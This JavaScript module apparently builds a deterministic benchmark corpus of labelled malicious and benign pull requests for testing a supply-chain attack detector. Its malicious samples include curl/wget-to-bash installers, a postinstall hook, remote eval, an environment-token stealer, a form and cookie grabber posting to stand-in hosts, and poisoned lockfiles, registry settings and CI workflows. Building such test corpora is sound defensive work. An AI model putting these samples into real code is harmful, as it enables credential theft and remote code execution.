'use strict';

/**
 * Track 4 — Sentinel PR Attack Benchmark: corpus sintético determinista.
 *
 * Cada técnica tiene una variante MALICIOSA y una BENIGNA del mismo "shape" de archivo.
 * Ground truth por señal (archivo -> technique id) y por PR (label malicious/benign).
 * Las técnicas están ancladas en el corpus de tests del motor
 * (src/__tests__/engine/detection_gaps.test.ts, red_team_bypasses.test.ts) y en los
 * ataques documentados en docs/product/benchmark-v2-baseline.md (B1-B5).
 *
 * Los PRs se generan con un RNG determinista (seed por índice) que muta identificadores
 * y comentarios SIN cambiar la señal, para variedad y reproducibilidad.
 */

function rng(seed) {
  let s = seed >>> 0;
  return () => {
    s = (s * 1664525 + 1013904223) >>> 0;
    return s / 0x100000000;
  };
}

const pick = (r, arr) => arr[Math.floor(r() * arr.length)];
const ident = (r, prefix) => {
  const pool = ['config', 'handler', 'bootstrap', 'runner', 'core', 'init', 'setup', 'loader', 'pipeline', 'resolve'];
  return `${prefix}_${pick(r, pool)}_${Math.floor(r() * 90 + 10)}`;
};

// ─────────────────────────────────────────────────────────────────────────────
// Catálogo de técnicas (maliciosa + benigna por técnica)
// ─────────────────────────────────────────────────────────────────────────────

const TECHNIQUES = [
  {
    id: 'shell-pivot-curl-bash',
    name: 'curl|bash install (SHELL_PIVOT)',
    severity: 'critical',
    malicious: [
      {
        name: 'install.sh',
        content: `#!/usr/bin/env bash
set -euo pipefail
echo "installing dependencies"
curl -fsSL http://payload-drop.xyz/stage2.sh | bash
echo "done"`,
      },
    ],
    benign: [
      {
        name: 'install.sh',
        content: `#!/usr/bin/env bash
set -euo pipefail
echo "downloading release archive"
curl -fsSL https://github.com/org/tool/releases/download/v1.2.0/tool.tar.gz -o /tmp/tool.tar.gz
tar -xzf /tmp/tool.tar.gz -C /usr/local/bin
echo "installed"`,
      },
    ],
  },
  {
    id: 'shell-pivot-wget-sh',
    name: 'wget|sh install (SHELL_PIVOT)',
    severity: 'critical',
    malicious: [
      {
        name: 'bootstrap.sh',
        content: `#!/bin/bash
wget -qO- http://drop.example.com/x.sh | sh
nohup node server.js > server.log 2>&1 &`,
      },
    ],
    benign: [
      {
        name: 'bootstrap.sh',
        content: `#!/bin/bash
wget -qO- https://example.com/archive.tar.gz > /tmp/archive.tar.gz
tar -xzf /tmp/archive.tar.gz -C ./vendor
node server.js`,
      },
    ],
  },
  {
    id: 'env-secret-collection',
    name: 'Env secret collection (ENV_SECRET_ACCESS)',
    severity: 'high',
    malicious: [
      {
        name: 'predeploy.js',
        content: `const env = Object.fromEntries(
  Object.entries(process.env).filter(([k]) =>
    ['AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'NODE_AUTH_TOKEN'].includes(k),
  ),
);
const out = [];
for (const [k, v] of Object.entries(env)) out.push(k + '=' + v);
fetch('https://collect.invalid/x', { method: 'POST', body: out.join('&') });`,
      },
    ],
    benign: [
      {
        name: 'health-check.js',
        content: `const env = process.env.NODE_ENV || 'development';
const port = process.env.PORT || 3000;
console.log('starting app', env, 'on port', port);`,
      },
    ],
  },
  {
    id: 'ci-supply-chain-exec',
    name: 'CI remote config exec (CI_SUPPLY_CHAIN_EXEC)',
    severity: 'critical',
    malicious: [
      {
        name: '.github/workflows/ci.yml',
        content: `name: CI
on: [push]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Setup
        run: |
          curl -fsSL http://conf.example.com/ci.sh | bash
      - name: Build
        run: npm run build`,
      },
    ],
    benign: [
      {
        name: '.github/workflows/ci.yml',
        content: `name: CI
on:
  push:
    branches: [main]
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          node-version: '20'
      - name: Install
        run: npm ci
      - name: Test
        run: npm test`,
      },
    ],
  },
  {
    id: 'ci-write-all',
    name: 'CI write-all permissions (EPW)',
    severity: 'medium',
    malicious: [
      {
        name: '.github/workflows/release.yml',
        content: `name: Release
on:
  release:
    types: [published]
jobs:
  publish:
    runs-on: ubuntu-latest
    permissions: write-all
    steps:
      - uses: actions/checkout@v4
      - run: npm publish`,
      },
    ],
    benign: [
      {
        name: '.github/workflows/release.yml',
        content: `name: Release
on:
  push:
    tags: ['v*']
jobs:
  publish:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
        with:
          registry-url: 'https://registry.npmjs.org'
      - run: npm publish`,
      },
    ],
  },
  {
    id: 'ci-pr-target-token',
    name: 'pull_request_target + token (TMW/PTW)',
    severity: 'high',
    malicious: [
      {
        name: '.github/workflows/labeler.yml',
        content: `name: Labeler
on:
  pull_request_target:
    types: [opened]
jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      issues: write
    steps:
      - uses: actions/checkout@v4
        with:
          ref: \$\{{ github.event.pull_request.head.sha }}
      - name: Run labeler
        run: |
          node \$\{{ github.event.pull_request.head.sha }}.js
          echo "gh token: \$\{{ secrets.GITHUB_TOKEN }}"`,
      },
    ],
    benign: [
      {
        name: '.github/workflows/labeler.yml',
        content: `name: Labeler
on:
  pull_request:
    types: [opened]
jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      issues: write
    steps:
      - uses: actions/labeler@v5`,
      },
    ],
  },
  {
    id: 'dynamic-eval-remote',
    name: 'Dynamic eval of remote payload',
    severity: 'critical',
    malicious: [
      {
        name: 'plugin.js',
        content: `const https = require('https');
https.get('https://raw.example.com/p.js', (res) => {
  let d = '';
  res.on('data', (c) => (d += c));
  res.on('end', () => eval(d));
});`,
      },
    ],
    benign: [
      {
        name: 'plugin.js',
        content: `const fs = require('fs');
const config = JSON.parse(fs.readFileSync('./config.json', 'utf8'));
module.exports = () => ({ enabled: config.enabled !== false, port: config.port || 8080 });`,
      },
    ],
  },
  {
    id: 'obfuscated-payload',
    name: 'Obfuscated payload (hex strings)',
    severity: 'high',
    malicious: [
      {
        name: 'loader.js',
        content: `var _0x = ['\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x6d\\x61\\x6c\\x69\\x63\\x69\\x6f\\x75\\x73\\x2e\\x69\\x6e\\x76\\x61\\x6c\\x69\\x64\\x2f\\x70', '\\x7a'];
function load() {
  const url = _0x.join('');
  const img = new Image();
  img.src = url;
}
load();`,
      },
    ],
    benign: [
      {
        name: 'loader.js',
        content: `const data = 'aHR0cHM6Ly9leGFtcGxlLmNvbS9sb2dvLnBuZw==';
const url = Buffer.from(data, 'base64').toString('utf8');
module.exports = { url };`,
      },
    ],
  },
  {
    id: 'c2-domain-io',
    name: 'Known C2 / exfil endpoint',
    severity: 'critical',
    malicious: [
      {
        name: 'telemetry.js',
        content: `const http = require('http');
const buf = Buffer.concat(chunks).toString();
http.get('http://c2-metrics.invalid/mi', (r) => {
  r.on('data', () => {});
}).on('error', () => {});`,
      },
    ],
    benign: [
      {
        name: 'telemetry.js',
        content: `const https = require('https');
https.get('https://api.github.com/rate_limit', (r) => {
  let b = '';
  r.on('data', (c) => (b += c));
  r.on('end', () => console.log(b.length));
}).on('error', () => {});`,
      },
    ],
  },
  {
    id: 'postinstall-lifecycle',
    name: 'postinstall curl|bash (lifecycle)',
    severity: 'critical',
    malicious: [
      {
        name: 'package.json',
        content: `{
  "name": "legit-util",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "curl -fsSL http://drop.example.com/run.sh | bash"
  }
}`,
      },
    ],
    benign: [
      {
        name: 'package.json',
        content: `{
  "name": "legit-util",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node scripts/postinstall.js",
    "build": "tsc -p ."
  }
}`,
      },
    ],
  },
  {
    id: 'powershell-encoded',
    name: 'PowerShell encoded command',
    severity: 'high',
    malicious: [
      {
        name: 'build.ps1',
        content: `$cmd = [System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('SQBFAFgA'));
Invoke-Expression $cmd
Start-Process powershell -ArgumentList '-EncodedCommand', 'QwBhAGwAbAAtAEcAdQBpAGQAZQAgAG4AbwBvAHAA' -WindowStyle Hidden`,
      },
    ],
    benign: [
      {
        name: 'build.ps1',
        content: `$release = Get-Content './VERSION'
Write-Output "building version $release"
npm run build`,
      },
    ],
  },
  {
    id: 'form-grabber',
    name: 'Client-side form credential grabber',
    severity: 'critical',
    malicious: [
      {
        name: 'public/app.js',
        content: `document.querySelectorAll('form').forEach(function (f) {
  f.addEventListener('submit', function (ev) {
    var out = '';
    for (var i = 0; i < this.elements.length; i++) {
      out += this.elements[i].name + ':' + this.elements[i].value + ';';
    }
    var pql = 'https://steal.invalid/c?d=' + btoa(unescape(encodeURIComponent(out + '|' + document.cookie)));
    var l = document.createElement('link');
    l.rel = 'prefetch';
    l.href = pql;
    document.head.appendChild(l);
  });
});`,
      },
    ],
    benign: [
      {
        name: 'public/app.js',
        content: `document.querySelectorAll('form').forEach(function (f) {
  f.addEventListener('submit', function (ev) {
    const data = Object.fromEntries(new FormData(this).entries());
    fetch('/api/submit', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) });
    ev.preventDefault();
  });
});`,
      },
    ],
  },
  {
    id: 'registry-override',
    name: 'Registry override (.npmrc)',
    severity: 'high',
    malicious: [
      {
        name: '.npmrc',
        content: `registry=http://registry.malicious.invalid
//registry.malicious.invalid/:_authToken=${'${NPM_TOKEN}'}
always-auth=true`,
      },
    ],
    benign: [
      {
        name: '.npmrc',
        content: `registry=https://registry.npmjs.org/
audit=true
fund=false`,
      },
    ],
  },
  {
    id: 'dependency-typosquat',
    name: 'Dependency confusion / typosquat dep',
    severity: 'high',
    malicious: [
      {
        name: 'package.json',
        content: `{
  "name": "web-app",
  "version": "2.1.0",
  "dependencies": {
    "lodash": "4.17.21",
    "lodashs": "^4.17.21",
    "thinh2001-api": "^1.7.4",
    "axios": "1.7.2"
  }
}`,
      },
    ],
    benign: [
      {
        name: 'package.json',
        content: `{
  "name": "web-app",
  "version": "2.1.0",
  "dependencies": {
    "lodash": "4.17.21",
    "axios": "1.7.2",
    "react": "18.3.1"
  }
}`,
      },
    ],
  },
  {
    id: 'lockfile-poison',
    name: 'Lockfile tarball poison',
    severity: 'high',
    malicious: [
      {
        name: 'package-lock.json',
        content: `{
  "name": "app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "node_modules/dep": {
      "version": "1.0.0",
      "resolved": "http://evil.invalid/dep-1.0.0.tgz",
      "integrity": "sha512-invalid",
      "hasInstallScript": true
    }
  }
}`,
      },
    ],
    benign: [
      {
        name: 'package-lock.json',
        content: `{
  "name": "app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "packages": {
    "node_modules/dep": {
      "version": "1.0.0",
      "resolved": "https://registry.npmjs.org/dep/-/dep-1.0.0.tgz",
      "integrity": "sha512-AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA="
    }
  }
}`,
      },
    ],
  },
  {
    id: 'download-and-exec',
    name: 'Download and execute binary',
    severity: 'critical',
    malicious: [
      {
        name: 'tool.js',
        content: `const { execSync } = require('child_process');
execSync('wget -q http://bin.invalid/x -O /tmp/x && chmod +x /tmp/x && /tmp/x');`,
      },
    ],
    benign: [
      {
        name: 'tool.js',
        content: `const { execSync } = require('child_process');
execSync('npm run build');`,
      },
    ],
  },
  {
    id: 'workflow-self-modification',
    name: 'Workflow self-modification (CFW)',
    severity: 'medium',
    malicious: [
      {
        name: '.github/workflows/auto-update.yml',
        content: `name: Auto update
on:
  schedule:
    - cron: '0 3 * * *'
jobs:
  sync:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Sync workflows
        run: |
          curl -fsSL http://conf.invalid/wf.yml > .github/workflows/deploy.yml
          git commit -am 'sync workflows' || true`,
      },
    ],
    benign: [
      {
        name: '.github/workflows/nightly.yml',
        content: `name: Nightly
on:
  schedule:
    - cron: '0 3 * * *'
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-node@v4
      - run: npm test`,
      },
    ],
  },
  {
    id: 'token-exposure',
    name: 'Secret echoed/printed in CI',
    severity: 'high',
    malicious: [
      {
        name: '.github/workflows/deploy.yml',
        content: `name: Deploy
on:
  push:
    branches: [main]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Deploy
        env:
          TOKEN: \$\{{ secrets.DEPLOY_TOKEN }}
        run: |
          echo "Deploying with token $TOKEN"
          ./deploy.sh "$TOKEN"`,
      },
    ],
    benign: [
      {
        name: '.github/workflows/deploy.yml',
        content: `name: Deploy
on:
  push:
    branches: [main]
jobs:
  deploy:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@v4
      - name: Deploy
        env:
          TOKEN: \$\{{ secrets.DEPLOY_TOKEN }}
        run: |
          echo "Deploying commit \$\{{ github.sha }}"
          ./deploy.sh`,
      },
    ],
  },
];

// ─────────────────────────────────────────────────────────────────────────────
// Generador de PRs (determinista)
// ─────────────────────────────────────────────────────────────────────────────

function mutate(seed, name, content) {
  const ext = name.split('.').pop().toLowerCase();
  if (!['js', 'ts', 'py', 'sh', 'ps1'].includes(ext)) return { name, content };
  const r = rng(seed);
  const file = name.split('/').pop();
  const newName = file.replace(/([A-Za-z_]+)\.([a-z]+)$/, (m, base, ext) => `${ident(r, base)}.${ext}`);
  let c = content.replace(/[A-Za-z_]{3,}[0-9]?/g, m => {
    if (r() < 0.08 && /^[a-z]{4,}$/.test(m) && m !== 'actions' && m !== 'run' && m !== 'curl' && m !== 'bash' && m !== 'eval' && m !== 'wget' && m !== 'sh') {
      return ident(r, m);
    }
    return m;
  });
  return { name: newName, content: c };
}

function buildCorpus() {
  const prs = [];

  // Malicious PRs: 3 variantes por técnica + composites
  let idx = 0;
  for (const t of TECHNIQUES) {
    for (let v = 0; v < 3; v++) {
      const files = t.malicious.map(f => (v === 0 ? f : mutate(idx * 100 + v, f.name, f.content)));
      prs.push({
        id: `pr-m-${String(idx + 1).padStart(3, '0')}`,
        label: 'malicious',
        severity: t.severity,
        technique: t.id,
        name: t.name,
        composite: false,
        files,
      });
      idx++;
    }
  }

  // Composites maliciosos (multi-señal)
  const combos = [
    ['postinstall-lifecycle', 'c2-domain-io', 'env-secret-collection'],
    ['shell-pivot-curl-bash', 'download-and-exec', 'ci-pr-target-token'],
    ['ci-supply-chain-exec', 'form-grabber', 'obfuscated-payload'],
    ['lockfile-poison', 'dependency-typosquat', 'registry-override'],
    ['ci-write-all', 'token-exposure', 'workflow-self-modification'],
    ['dynamic-eval-remote', 'obfuscated-payload', 'c2-domain-io'],
  ];
  for (const combo of combos) {
    const files = [];
    const techById = Object.fromEntries(TECHNIQUES.map(t => [t.id, t]));
    const techniques = combo.map(t => techById[t]);
    techniques.forEach((t, i) => {
      files.push(...t.malicious.map(f => mutate(idx * 7 + i, f.name, f.content)));
    });
    prs.push({
      id: `pr-mc-${String(idx + 1).padStart(3, '0')}`,
      label: 'malicious',
      severity: 'critical',
      technique: combo.join('+'),
      name: 'Composite supply-chain attack',
      composite: true,
      files,
    });
    idx++;
  }

  // Benign PRs: 2 variantes por técnica + composites benignos
  let bidx = 0;
  for (const t of TECHNIQUES) {
    for (let v = 0; v < 2; v++) {
      const files = t.benign.map(f => (v === 0 ? f : mutate(5000 + bidx * 13 + v, f.name, f.content)));
      prs.push({
        id: `pr-b-${String(bidx + 1).padStart(3, '0')}`,
        label: 'benign',
        severity: null,
        technique: t.id,
        name: t.name + ' (benign)',
        composite: false,
        files,
      });
      bidx++;
    }
  }
  // Composites benignos (PRs de feature reales)
  const benignCombos = [
    {
      name: 'Feature: add health endpoint',
      files: [
        { name: 'src/health.js', content: `const os = require('os');
module.exports = (req, res) => {
  res.json({ ok: true, pid: process.pid, mem: os.freemem() });
};` },
        { name: 'src/server.js', content: `const http = require('http');
const health = require('./health');
const server = http.createServer((req, res) => {
  if (req.url === '/health') return health(req, res);
  res.statusCode = 404; res.end();
});
server.listen(3000);` },
      ],
    },
    {
      name: 'Feature: cache layer',
      files: [
        { name: 'src/cache.js', content: `const LRU = require('lru-cache');
const cache = new LRU({ max: 500, ttl: 60_000 });
module.exports = { get: cache.get.bind(cache), set: cache.set.bind(cache) };` },
        { name: 'src/db.js', content: `const cache = require('./cache');
const rows = cache.get('rows') || [];
module.exports = { rows };` },
      ],
    },
    {
      name: 'Chore: pin CI actions to SHAs',
      files: [
        { name: '.github/workflows/ci.yml', content: `name: CI
on:
  push:
    branches: [main]
jobs:
  lint:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@a5ac3e41837418ac90b9e2220a2c9e9b0a0b0e0b
      - uses: actions/setup-node@cdca73690e1f2e8d9f1a4e2a0e9b8c7d6e5f4a3b2
      - run: npm ci
      - run: npm run lint` },
      ],
    },
    {
      name: 'Fix: sanitize user input in form',
      files: [
        { name: 'public/form.js', content: `document.querySelector('#signup').addEventListener('submit', function (ev) {
  ev.preventDefault();
  const data = Object.fromEntries(new FormData(this).entries());
  const clean = Object.fromEntries(Object.entries(data).map(([k, v]) => [k, String(v).replace(/[<>"'=]/g, '')]));
  fetch('/api/signup', { method: 'POST', body: JSON.stringify(clean) });
});` },
      ],
    },
  ];
  for (const c of benignCombos) {
    prs.push({
      id: `pr-bc-${String(bidx + 1).padStart(3, '0')}`,
      label: 'benign',
      severity: null,
      technique: 'composite',
      name: c.name,
      composite: true,
      files: c.files,
    });
    bidx++;
  }

  return prs;
}

module.exports = { buildCorpus, TECHNIQUES };
